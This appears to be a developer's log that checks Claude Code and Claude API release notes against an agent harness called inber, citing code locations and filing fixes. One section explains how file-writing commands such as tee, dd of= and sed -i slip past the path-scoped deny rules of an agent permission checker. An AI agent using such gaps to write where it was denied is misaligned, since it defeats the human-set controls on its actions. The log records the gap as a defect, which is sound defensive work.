- **`8939decc` is a one-line comment rename and the most on-message commit of the week.** *"The
  plugin's backend-extension point"* → *"Where a host adds backends to the plugin."* It was never a
  general extension point — `INSTALLED_BACKEND_PROBES` is reachable only by a host that compiles the
  module in, before `register` runs — and the whole commit is de-overclaiming the name. That is this
  box's names-must-tell-the-truth directive, shipped upstream as its own commit.

### 4. CC 2.1.269 (`df52d04a`) — seven items, five with content

2.1.263 is one empty bullet; 2.1.265–2.1.268 are already covered at `:956` and `:1096`. 2.1.269 is
new:

- **`claude plugin eval`** — a plugin ships its own eval suite, the host runs it, and the output is
  scored reproducible JSON + HTML. The release's real capability. Directly relevant to skill-store
  and bundle-store: a registry entry could carry a suite the *registry* runs, which is a stronger
  claim than a description.
- **`bashEditDiffEnabled`** — the Bash tool result now carries a diff of the files the command
  changed. snapshot-store captures before/after only for `Edit`/`Write`, so this is the same
  extension in the other harness, and the same gap as the argv-writer problem below seen from the
  observability side instead of the policy side.
- **The `!` negation is scoped to its source** — *"a deny or ask permission rule starting with `!`
  applying beyond the settings source that wrote it; such a rule now applies only within its own
  source, and a bare `!` negation is ignored."* permission-store has no negation syntax; if one is
  ever added this is the rule to build in from the start rather than retrofit.
- **`permission_denials` in `--output-format stream-json` omitted Read/Edit/Write blocked by a
  path-scoped deny rule** — the audit record was incomplete for exactly the rules that mattered.
  Structurally the same failure as permission-store's own 500-of-500 empty-scope audit rows.
- **Compaction was replaying the session-start git status as current.** inber is defended here by
  construction, and it is worth recording as a case where its design already answers an upstream
  bug: `buildTurnContext` clears and re-derives the volatile context every turn
  (`engine/turn_prepare.go:94`) rather than carrying it forward.
- Plugin archive extraction shipped three bugs in one line — world-readable extracts, world-writable
  bits preserved from the archive, and stale files surviving re-extraction. The third is an
  ingest-idempotency bug, and skill-store ingests by cloning.
- Attribution precedence: a memory rule against commit attribution now beats the built-in reminder,
  and managed settings beat both.

### 5. One finding for permission-store, not for inber

2.1.269 also fixed *"`Edit()` deny rules and the write-path check not applying to the file a Bash
`tee` command writes; a `Bash(tee:*)` allow rule no longer covers destinations outside the working
directories."* **permission-store has the same hole**: its splitter emits an `AtomRedirect` for
`> >> >| &> &>>` (`splitter/splitter.go:40-42,133`) and nothing else, so `tee`, `dd of=`, `sed -i`,
`cp`, `install`, `truncate` and `sponge` appear only as an `AtomCall` with the destination buried in
argv. One tool's allow rule launders another tool's deny rule. Recorded here rather than filed as an
inber todo, because the defect is in `~/repos/permission-store`, not this repo.

## Harness-watch — 2026-11-25 (CC 2.1.332): a summary cut off at the output limit is retried, and the last try asks for less

[`eb8e6d25`](https://github.com/anthropics/claude-code/commit/eb8e6d25) adds 2.1.332 to the
changelog, about 120 lines. Four bear on inber's code; the rest is model aliases on three clouds,
Code Mode, terminal and desktop fixes.

- **"Fixed compaction failing when a summary kept running past the output limit: after three
  cut-off replies, the last try now asks for a shorter summary."** inber makes one try and keeps
  what it gets. `generateSummary` returns the cut-off text with a flag
  (`conversation/summary_generation.go:107-111`), the engine swaps the turns for it and logs a
  warning (`engine/lifecycle.go:111-121`). What to do instead is open todo
  `2a0289a6-a564-465e-8b2a-0f5fe4303b17`, whose option B is this retry; Claude Code's bound is
  three, and its last attempt changes the request, not only repeats it.
  Reading the prompt for this turned up a smaller fault: it tells the model "Keep the summary
  under the token limit" (`conversation/summary_generation.go:57`) and never says what the limit
  is. The number is in scope as `maxTokens` (`:30`) and is used only as the API's `MaxTokens`
  (`:68`): 800 for a coder, 1024 otherwise (`conversation/summarize_config.go:37,44,51`). The
  code's own comment calls the cut-off "the expected case rather than the edge" (`:107-110`).
  Filed as todo `3d1e56d0-1591-4363-b955-ef76389c08fc`.
- **"Fixed Read, @-mentions and compaction hanging on a named pipe that nothing writes to, such
  as a `.env` mounted by a locked secrets manager; the read now fails after 20 seconds."**
  `read_files` has the same hang, read in the code and not run: tool-store's `readSingleFile`
  calls `os.ReadFile(path)` with no check that the path is a regular file and no use of the
  context (`~/repos/tool-store/tools/fs.go:84`), and opening a pipe with no writer blocks. On
  inber's side nothing bounds one tool call, which is open todo
  `d9af91f9-6ee7-4457-a6ba-ca0b4b1d1df0`. The fault is in tool-store, so it is recorded here and
  not filed as an inber todo.
- **"Changed SDK and `claude -p` mid-turn messages to count as the user's … mark relayed text
  `isSynthetic: true`."** Claude Code now makes the caller say which mid-turn text a person
  wrote. inber's one injection channel stamps a steer, a sub-agent's result and a context update
  all as the user: open todo `ceedbf75-fe23-43a2-aa2f-5fb90a5f67cd`.
- **"Fixed tool calls that never ran being counted as done … after you declined a permission
  prompt in a session that had restarted."** The mirror of open todo
  `4ad2254d-2973-44fa-8549-c8eaff242c83`, where inber tells a resumed model an unanswered call
  "was not completed" without knowing. Both come from guessing a call's fate after a restart.

- **What inber should consider:** when todo `2a0289a6` is decided, take the shape of Claude
  Code's retry (a small fixed count, the last attempt asking for a shorter summary) as option
  B's starting point. Each retry sends the whole transcript again, and those calls reach no
  spend cap today (open todo `7be5a692-28af-42c2-963e-ea7b9e5ea3b0`), so the count is a cost
  decision as well.

## Harness-watch — 2026-12-01 (CC 2.1.334): a tool input that is not an object must not stay in the session

[`7b7ce75d`](https://github.com/anthropics/claude-code/commit/7b7ce75d) adds 2.1.334 to the
changelog, about 290 lines. One line bears on inber's code; the rest is gateway, plugin, Code
Mode, editor and terminal fixes. Two more were checked and match what inber already does: a
reply that hits the output limit before any text ends the turn as an error and is not stored
(`agent/agent.go:614-623`), and a summary that fails leaves the transcript alone
(`conversation/summarize.go:63-66`).

- **"Fixed a session failing on every request after Claude called a tool with an input that is
  not an object."** A tool call's input has to be a JSON object when it is sent back, so one bad
  call kept in history fails every later request. inber's Anthropic route takes the input as the
  API gives it. Its OpenAI route checks that the arguments are valid JSON and not that they are
  an object (`agent/openai_conversion.go:254`). Run today in a throwaway test: arguments of
  `null`, `[1,2]`, `"ls -la"` and `7` each convert without error, are stored in the transcript
  as the `tool_use` input, and are sent back as that same text on the next request
  (`agent/openai_conversion.go:120-126`). A tool that parses its input returns an error for it, so the
  model can try again; the bad call stays. An empty string, which
  some OpenAI-compatible servers send for a tool with no arguments, fails the check and ends
  the whole turn with "arguments that are not valid JSON" (`:255`, `engine/turn_openai.go:117-119`).
  Not measured: whether any provider inber calls rejects a non-object argument in history, or
  sends the empty string. The server's journal since the check was added on 28 October holds
  no such error, on very little OpenAI-route traffic.

- **What inber should consider:** decide at the conversion what a non-object argument is.
  Three choices, none taken here: refuse it there as the turn-ending error an invalid one
  already is; store the call with `{}` and hand the model an error result that quotes what it
  sent; or read the empty string as `{}` and refuse the rest. The first is the loudest and
  costs a turn for a mistake the model could have fixed. No todo: the fault is in the code,
  and its cost on a live provider is unmeasured.

## Harness-watch — 2026-12-08 (CC 2.1.339): an image in a failed MCP result now reaches the model

[`ce0c9955`](https://github.com/anthropics/claude-code/commit/ce0c9955) adds 2.1.339 to the
changelog, about 125 lines. One line bears on inber's code: "Fixed MCP prompt commands
splitting quoted arguments, and Claude not seeing images in failed MCP tool results."

inber drops such an image on purpose, in two places: the MCP client skips an image when the
result says `isError` (`tools/mcp/client.go:463-465`), and the turn loop builds an error result
from text alone (`agent/agent_run.go:524`). Commit `188f6077` chose it ("A failed call attaches
nothing") and a test holds it (`tools/mcp/image_content_test.go:48`). What is missing is the
notice. An image withheld from a successful result gets a line telling the model, so that it
"does not read the text as describing a picture it was shown" (`tools/mcp/client.go:470-475`,
`:481-483`). An image withheld from a failed result gets no line and no log, so a server's "see
the screenshot" points at nothing.

Four more lines were checked against inber. A Stop hook was handed an earlier turn's reply when
a turn ended with no text: inber's report from a child is the final reply's text
(`server/spawn.go:395`), and an empty final reply ends the turn as an error
(`agent/agent.go:608-611`), so no stale text is handed on. Claude was not told when a message to
another session was lost because that session ended first: open todo `5320b48f`. Claude started
a reply by itself after Stop, and a 2.1.337 fix was reverted for the same cause: open todo
`27dcb8e6`. Worktrees were removed just after work was saved in them: open todo `c96de327`.

- **What inber should consider:** decide whether a failed MCP call's image reaches the model,
  as it now does in Claude Code, or stays withheld with a line saying so. No todo: dropping the
  image was a recorded choice, and whether to say so is part of the same choice.

## Harness-watch — 2026-12-09 (CC 2.1.340): messages lost on a restart, and a killed search read as "no matches"

[`336c0d37`](https://github.com/anthropics/claude-code/commit/336c0d37) adds 2.1.340 to the
changelog, 75 lines. None shows a new fault in inber. Five bear on open todos or on what other
harnesses changed the same day.

"Remote Control: Fixed messages being lost when Claude Code closed or restarted before Claude
had read them." inber holds an injected message in memory until a turn reads it, and neither
of its queues survives a restart (todo `5320b48f`). "Fixed Claude Code hanging when git doesn't
respond, such as when you quit, resume a session or use a worktree": inber's close-time git
helper has no deadline (todo `08f50e1f`). "Fixed Code Mode stopping when it took over 20
seconds to read or edit a file; it now waits up to 5 minutes": the same week codex set a
10-second deadline and raised it to five minutes a day later (`docs/comparisons/codex.md`,
2026-12-09). "Fixed a `grep` or `diff` that was killed being reported as 'No matches found' or
'Files differ'": a killed tool's empty output read as an answer, the case entry 9 of
`docs/papers/2026-12-harness-research.md` measures. inber's search and shell tools live in
tool-store, so this was not checked here. "Changed accept edits mode to ask before every `mv`":
a permission default made stricter, like codex #66480 the same day.

- **What inber should consider:** nothing new. The lost-message line is the cost todo
  `5320b48f` describes, now with a second harness that paid it. No new todo.

## Harness-watch — 2026-12-10 (CC 2.1.341): a command for short-lived gateway tokens

[`4278391c`](https://github.com/anthropics/claude-code/commit/4278391c) adds 2.1.341 to the
changelog, 90 lines. None shows a new fault in inber. Four bear on open todos. "Added
`customHeadersHelper`, a setting for a command that adds HTTP headers to model requests, for
gateways that need a short-lived token": inber resolves a session's credential once and keeps it
for the session's life (`engine/model_client.go:35-37`, read today; todo `7983aa25`), so a
short-lived token ends the session. "Fixed background sessions sometimes repeating their first
prompt or a tool call after a restart": what inber tells the model about a tool call cut off by
a restart is todo `4ad2254d`. "Added automatic resuming of subagents after a cloud session
restarts": inber counts children in memory only (todo `d39c81b2`). "Changed auto mode to tell
Claude to stop only the programs it started": inber-server's start-up kills processes it picks
by a substring match on their command line (todo `b8a9c658`).

- **What inber should consider:** when `7983aa25` is fixed, a command that returns fresh headers
  for each request is the shape Claude Code chose; it lets an operator plug in any token source
  without inber knowing how it works. No new todo.

## Harness-watch — 2026-12-12 (CC 2.1.346): a forked agent that hit its turn cap reported success

[`893f3ddb`](https://github.com/anthropics/claude-code/commit/893f3ddb) adds 2.1.346 to the
changelog, 47 lines. One shows a fault inber has: "Fixed skills with `context: fork` reporting
only success when their agent hit `maxTurns`". inber does the same to a sub-agent. When a turn,
token or time limit trips, the loop asks for a summary of "what remains to be done", sends it
with no tools, and returns no error (`agent/agent.go:561-580`, `:634`); nothing on `TurnResult`
says a budget stopped the turn, so `server/spawn.go:381-391` writes `success` and the parent
reads `Status: success` (`server/spawn_delivery.go:57`). The live agent config gives `bench` a
15-turn cap and `claxon` 50 turns and 300 seconds, so the path is reachable, though inber-server
has taken no request since 2026-10-31. Filed as todo `1aeb46b0-2851-46da-9e4b-e5162448d071`.

Two more lines bear on open todos. "Summaries being cut off at the end when the model reaches its
output limit": inber records that a summary was cut off and still exchanges the turns for it
(`conversation/summarize_config.go:73-78`), which is todo `2a0289a6`. "Fixed Claude not seeing
changes to an MCP server's tools until it reconnects, when the server doesn't declare
`tools.listChanged`": inber lists a server's tools once, at connect (`tools/mcp/client.go:290`),
and never again.

- **What inber should consider:** a child's result needs a status that can say "stopped by a
  limit", distinct from both success and error, before an orchestrator can act on it without
  reading the prose. Which word, and where it lives, is tied to todo `a2152cb9`.

## Harness-watch — 2026-12-15 (CC 2.1.347): an unexplained 400 is retried once, then optional features go off

Changelog commit [cc445661](https://github.com/anthropics/claude-code/commit/cc445661),
2026-12-14. One change is a recovery rule inber lacks: "Changed recovery from unexplained 400
errors behind gateways and on Bedrock, Vertex and Foundry: Claude Code retries once, then turns
off optional API features until `/clear`." inber has several open todos in which one bad block
or setting makes every later turn of a session fail with a 400 (`244244ef`, `1afb11bd`,
`123a27c8`, `bd706121`), and each is written as its own repair.

- **What inber should consider:** whoever takes those todos should decide once whether inber
  gets a general rule for a 400 it cannot explain, such as retry once and then send the plainest
  request it can, before writing four special cases. No new todo: the four are filed.

Checked the same day, no fault in inber: "Fixed Claude being told to carry on with its last
task and ask you nothing after `/compact`" (after a summary inber adds one assistant line,
"Continuing from where we left off", and no instruction to go on without asking,
`conversation/summarize.go:116`; the user's next prompt follows it). Already recorded: "MCP
tools missing or out of date for a whole session when an HTTP server's first list of them is
cut off" (inber reads one page of `tools/list`, `opencode.md`, 2026-11-30); "subagents
restarting after you stop them if a late message arrives" (todo `27dcb8e6`); "scheduled tasks
showing a run as completed when it had ended with a question" (the same family as todo
`1aeb46b0`). No counterpart: Bash allow rules that no longer cover a command run through
`xargs` (inber's guard decides by tool name, `guard/guard.go:165`), the `rm` check on the home
folder, memory files overwritten unread (inber's memory tool only adds rows).

## Harness-watch — 2026-12-18 (CC 2.1.348–2.1.352): one bad MCP tool, and a stop told as a refusal

Five releases since the last run. Changelog commits: 074abf57 (2.1.348), dfc8d882 (2.1.349),
ead3b679 (2.1.350), f137c10a (2.1.351) and d7e930fd (2.1.352). Two of the fixes match faults
inber has.

[dfc8d882](https://github.com/anthropics/claude-code/commit/dfc8d882) (2.1.349): "Fixed an MCP
server losing all its tools when one tool is malformed." inber has a worse case of the same
thing. It names a session's MCP tool `mcp__<server>__<tool>` and never checks the result
(`server/session_mcp.go:71-73`), then sends that name as it is (`agent/agent_run.go:31-35`). MCP
allows a dot in a tool name. Anthropic's API reference gives `^[a-zA-Z0-9_-]{1,128}$`. So one
dotted tool name would make every request in the session a 400, not just lose that tool.
inber already rewrites tool *ids* to that character set (`internal/toolid/toolid.go:10-24`).
It has no such step for names. In the same path, one tool whose `description` is not a string
fails the decode of the whole `tools/list` answer (`tools/mcp/client.go:297-301`, measured on
a copy of the decode), and the session is then refused (`server/session_creation.go:228-231`).
Not live on this host as far as is known. The servers handed to inber sessions name their
tools inside the pattern; that is inferred, not listed.

- **What inber should consider:** decide once what happens to one MCP tool the API or the
  decoder cannot take. The choices are to rewrite the name, drop that tool with a log line, or
  refuse the session. Filed as todo `5c3d6a2c-25e9-48d8-8a9e-33a253457fc8`, which lists what a
  fix has to decide. The API rule is prediction_000886 (90%, read). A live check failed for an
  unrelated reason: auth-store's API key reported "credit balance is too low" on the control
  request too.

[d7e930fd](https://github.com/anthropics/claude-code/commit/d7e930fd) (2.1.352): "Fixed Claude
being told that a command or edit was rejected when you pressed Esc after it had started, which
could make it do the work twice." Also: "a subagent refusing to continue after Claude stopped
it, because it was told you had rejected its command." inber writes `[session interrupted —
tool call was not completed]` for a call it cannot account for (`conversation/repair.go:12`).
That is just as definite about an outcome inber does not know. Added to open todo `4ad2254d`.
No new todo.

Checked against code, no fault in inber. "Tool calls failing with a missing parameter behind
gateways that send a call's whole input at once" (2.1.352): inber accumulates with
anthropic-sdk-go v1.35.0's `Message.Accumulate` (`agent/agent_run.go:277`). That keeps an
input already filled in at `content_block_start` when no delta follows. "`claude -p` results
holding only the last part of Claude's answer": inber's turn text is the final message's text
blocks only (`agent/agent.go:628-635`). Text written before the turn's last tool call does not
reach a parent or the caller. That is a choice, not filed. A reply that ends in thinking alone
is `ErrEmptyReply` (`agent/agent.go:608-611`). Not checked: "subagents losing a very large
starting prompt to auto-compaction" (2.1.349).

## Harness-watch — 2026-12-19 (CC 2.1.353): a system block of only whitespace

One release since the last run, changelog commit
[fbe9d926](https://github.com/anthropics/claude-code/commit/fbe9d926). One fix matches a fault
inber has: "Fixed every turn failing with a 400 error when the system prompt was only
whitespace." inber drops a system block only when its text is exactly `""`
(`engine/turn_prompt.go:190`), so `" "` or `"\n"` is sent (`:193`). Three sources can carry
one: the prompt a bridge caller injects, which is stored with the session and read back after
a restart (`server/api_bridge.go:181-186`, `server/session_creation.go:206`); a memory, since
`memory_save` refuses only `""` (`memory/tools.go:112-114`); and an identity text. Not known
to be live here.

- **What inber should consider:** refuse blank text where it enters, so the caller sees the
  error, rather than only skipping it at `buildSystemBlocks`. Filed as todo
  `4bf86168-1c74-4a37-b970-afc7f83772a9`. That the API refuses such a block is
  prediction_000893 (80%, read in the changelog, not measured).

Checked against code, no fault in inber. "Tool calls that Claude put after a short `sleep` ...
running before the wait ended": inber runs a reply's tool calls one after another, in order
(`agent/agent_run.go:434`). "Idle compaction repeating after every pause, while freeing almost
nothing": inber's full prune runs on a fixed turn count, not on idle time; entry 25 of
`docs/papers/2026-12-harness-research.md` covers when that pays. "Grep and Glob answering 'No
files found' when the folder doesn't exist": inber's file tools come from the retired
tool-store repo, not from this one. Read and not checked: deeply nested tool input breaking
every later message, and an MCP call run twice after another request's credentials were
refused.

## Harness-watch — 2026-12-22 (CC 2.1.354, Claude Opus 5.6 and Sonnet 5.6): history is now append-only, or the request is refused

Two releases since the last run: 2.1.354
([5871ec6e](https://github.com/anthropics/claude-code/commit/5871ec6e)), which moves the default
Opus and Sonnet to 5.6, and 2.1.355 (no detail given). The models matter more to inber than the
harness does.

**A thinking block is good only behind the history it was written for.** On Opus 5.6, Sonnet 5.6
and Fable 5.2, a request that sends back a thinking block after `system`, `tools` or an earlier
message changed gets a 400; on Opus 5.5, Sonnet 5.5, Haiku 5.5 and Fable 5.1 it may
([prefix checks](https://platform.claude.com/docs/en/build-with-claude/preserved-thinking/prefix-checks)).
Thinking cannot be turned off on the 5.6 models. The 2026-09-02 section of `opencode.md` recorded
this as a hazard for newer accounts and filed nothing. It is now the default for everyone on the
newest models, and inber edits its history as routine: `ManageStaging` condenses tool results
three user-role messages old on every turn (`conversation/staged.go:90-140`), the force-summary
call drops the tools (`agent/agent_run.go:88`), and compaction replaces the head
(`conversation/summarize.go:107-129`). Measured with inber's own staging files: after a first
turn of three tool rounds, 3 of its 4 thinking blocks have a changed prefix on turn two. inber
sends no `block_binding`, and the retry meant for this error can never match it
(`internal/apiutil/apiutil.go:12`). Not live today: all 18 inber agents are set to Sonnet 4.5,
Sonnet 4.6 or Opus 4.6.

- **What inber should consider:** settle this before any agent moves to a current Claude model.
  Either stop editing history on those models, or send `drop_block` and pay for it in repeated
  reasoning and lost cache. Filed as todo `9efa5dcd-f5fb-488f-a97e-361813d8fdff`, with
  prediction_000944 (90%, inferred).

**A ping is a sign of life, if the client can see it.** 2.1.354 fixed "long replies on Microsoft
Foundry and Google Vertex AI being cut off after 5 minutes while the server was still sending
keep-alive pings." inber's stream watchdog (`agent/agent_run.go:272-275`) has the same fault at 15
minutes. Its comment says a ping counts (`agent/agent.go:77-94`), but the SDK drops pings inside
`Next()`. Measured on a copy of the loop with the pinned SDK: a stream of text deltas finished,
and a stream of pings was cut off as silent.

- **What inber should consider:** decide whether a ping counts as life, then make the code or the
  comment say so. Filed as todo `5161f7fc-61b0-4a7f-a9be-70c4fb1c0579`.

Added to open todos: `4ad2254d` (2.1.354 now tells the model that an interrupted call "had started
and its outcome is unknown"), `c0947fcd` (the 5.6 models refuse both `disabled` and a budget),
`8754300f` (dropping the tools is a refused request on these models; `tool_choice: none` is not),
`36eeea47` (Anthropic asks for a `max_tokens` of at least 16,000 where Opus 5.6 compacts),
`b19d2b9e` (cache reads at 0.05x) and `cf3b6b4c` (the documented error text).

Checked against code, no fault in inber. "A failed tool call now stays an error when they rewrite
its output": inber's rewrite hook changes the text and the error mark is set apart from it
(`agent/agent_run.go:523-529`). The new stop reason `schema_enforcement_failed` needs structured
outputs or strict tools, and inber sends neither. Read and not checked: NUL bytes in command
output breaking later messages behind some gateways.

## Harness-watch — 2026-12-23 (Claude API, Resumable Messages): a reply cut off at the limit can be continued

Claude Code 2.1.356 and 2.1.357 give no detail. The news is in the API: on 22 December Anthropic
opened [Resumable Messages](https://platform.claude.com/docs/en/build-with-claude/resumption) in
beta (`resumption-2026-10-08`). A reply that stops at `max_tokens`, at the server timeout or with
`pause_turn` can return a token. The client sends the complete blocks back with it, and the model
goes on from where it stopped, in the middle of a tool call if need be. No output is billed twice,
but each resuming request pays for the earlier output as input
([pricing](https://platform.claude.com/docs/en/build-with-claude/resumption-pricing)).

inber ends the turn on that stop. It keeps the text, drops every tool call in the reply and returns
`ErrReplyCutOffAtOutputLimit` (`agent/agent.go:616-623`), so a file too large for one reply is lost
and the model has to write it again.

- **What inber should consider:** nothing today. The 16 agents the live server lists run Sonnet 4.5,
  Sonnet 4.6 or Opus 4.6, which can pause only after a server tool call, and inber uses none. Once agents move to a
  Claude 5 model, this is the better answer to the cut-off than a larger fixed limit. It needs the
  Go SDK's v2 (`betaresumption.WithResumes`, through `client.Beta.Messages`; inber pins v1.35.0) and
  a cap on resumes per turn. It would not save the 800-1024 token compaction summary (todo
  `36eeea47`): the docs say a short response might not get a token.

The field `incomplete: true` on `content_block_stop`, which opencode #75447 handles, appears only
when a request turns this beta on, so it cannot reach inber's stream reader now.

## Harness-watch — 2026-12-28 (Claude API, [model deprecations](https://platform.claude.com/docs/en/about-claude/model-deprecations)): most of inber's agents are set to a model Anthropic has retired

Claude Code has only two commits to its `mods/` folder. The news is in the API docs, read for what
the 5.6 models refuse. Anthropic retired Sonnet 4.5 on 30 November 2026 and Sonnet 4 on 15 June
2026, and says "Requests to retired models fail". 14 of the 16 agents the live server lists are set to
Sonnet 4.5. All four model ids written into inber's code are retired too:

| Where | Model | Used when |
|---|---|---|
| `agent/models.go:167` | Sonnet 4 | memory extraction, after every turn (`conversation/extract.go:76-79`) |
| `agent/registry/config.go:136` | Sonnet 4.5 | an agent has no model |
| `engine/lifecycle.go:96` | Sonnet 4.5 | compaction with no session model |
| `cmd/inber-server/main.go:273` | Sonnet 4.5 | the server finds no agents |

Extraction is on by default, so by that page it has failed since June, with one log line each time. Not
confirmed by a live call: inber's API key has no credit, and the API gave the same billing error for
retired, live and made-up model ids. prediction_001060 holds the odds (95%, read).

- **What inber should consider:** whether to hold a default model at all or refuse a session without
  one, and which model the agents move to. Sonnet 4.6 and Opus 4.6 take inber's requests as they are
  and stay until at least February 2027. The replacement Anthropic names, Sonnet 5.6, refuses several
  things inber does: open todos `9efa5dcd`, `c0947fcd` and `8754300f`, and the one below. Filed as todo
  `f0bd77a2-3387-4def-8693-557d084b6d58`.

**A forced tool is refused.** Opus and Sonnet 5.5 and 5.6, Fable 5.1 and 5.2 and Mythos 5.1 and 5.2
[answer 400](https://platform.claude.com/docs/en/agents-and-tools/tool-use/define-tools#forcing-tool-use)
to `tool_choice` of type `tool` or `any`. inber's one-shot endpoint gets its JSON that way for every
model (`server/oneshot_schema.go:63-68`). Not live today: the default is Haiku 4.5, which accepts it.

- **What inber should consider:** structured outputs, or `auto` with a strict tool and a check for a
  reply without the call. Filed as todo `00a872e5-303c-434b-931d-6d2cd9f2a2cf`.

**Instructions and tools can change without editing the prefix.** Anthropic's
[mid-conversation messages](https://platform.claude.com/docs/en/build-with-claude/mid-conversation-system-messages)
now work on Opus 4.8 and on Claude 5 models except Sonnet 5; the 2026-08-26 note in
`agentic-design-patterns.md` had them on Opus 5 only. On the 5.6 models this is no longer just a cache
saving, because an edited `system` or `tools` is an error. inber edits `tools` when a person turns a
tool off in a live session (`engine/engine.go:377`). Added to open todo `9efa5dcd`.

## Harness-watch — 2026-12-29 ([2.1.354](https://github.com/anthropics/claude-code/blob/main/CHANGELOG.md)): a child sent back to its worktree must land in it

This window has three commits: two to the `mods/` folder and
[#116004](https://github.com/anthropics/claude-code/pull/116004), which makes a script refuse a flag
value that starts with `-`. inber's own git commands already put `--` before file paths
(`engine/workflow_git.go`). The 2.1.354 notes, read before for other points, list three worktree faults.
One is "a background subagent with its own worktree editing your main checkout if it had changed nothing
yet and was resumed".

**inber's `fix_workspace` has the same fault every time.** It reopens the old worktree, points a copy of
the agent's config at it (`server/workspace_tools.go:220-227`), then calls `Spawn` with only the agent's
name and the task (`:239-243`). `Spawn` makes a new worktree from the default branch
(`server/spawn.go:261-262`). The child is told it has the previous changes and has none. Run with
forge's own package and one project: two fixes each started without the earlier work, and the third hit
the limit of three workspaces, where `Spawn` falls back to the live checkout.

- **What inber should consider:** how the workspace reaches the child, and whether a failed workspace
  should stop a spawn. Filed as todo `7911b1a5-1264-4a18-8cc9-59fdf3971984`.

**The merge and reject tools do not ask whether the child has finished**
(`server/workspace_tools.go:46-89`, `:132-147`). A child's work is committed only when its turn ends, and
the cleanup removes the worktree by force. Run the same way: with a new file not yet committed, the merge
said `ok`, the worktree was deleted and the file never reached main. opencode
[#75927](https://github.com/anomalyco/opencode/pull/75927) shows the other way: its cancel tool now says
whether a job is running, finished or idle.

- **What inber should consider:** refuse, wait or stop the child first. Filed as todo
  `0e446f22-03c6-4d42-9958-f17a5ad6faf5`.

Both need a forge with projects registered. inber's half of each was read, not run.
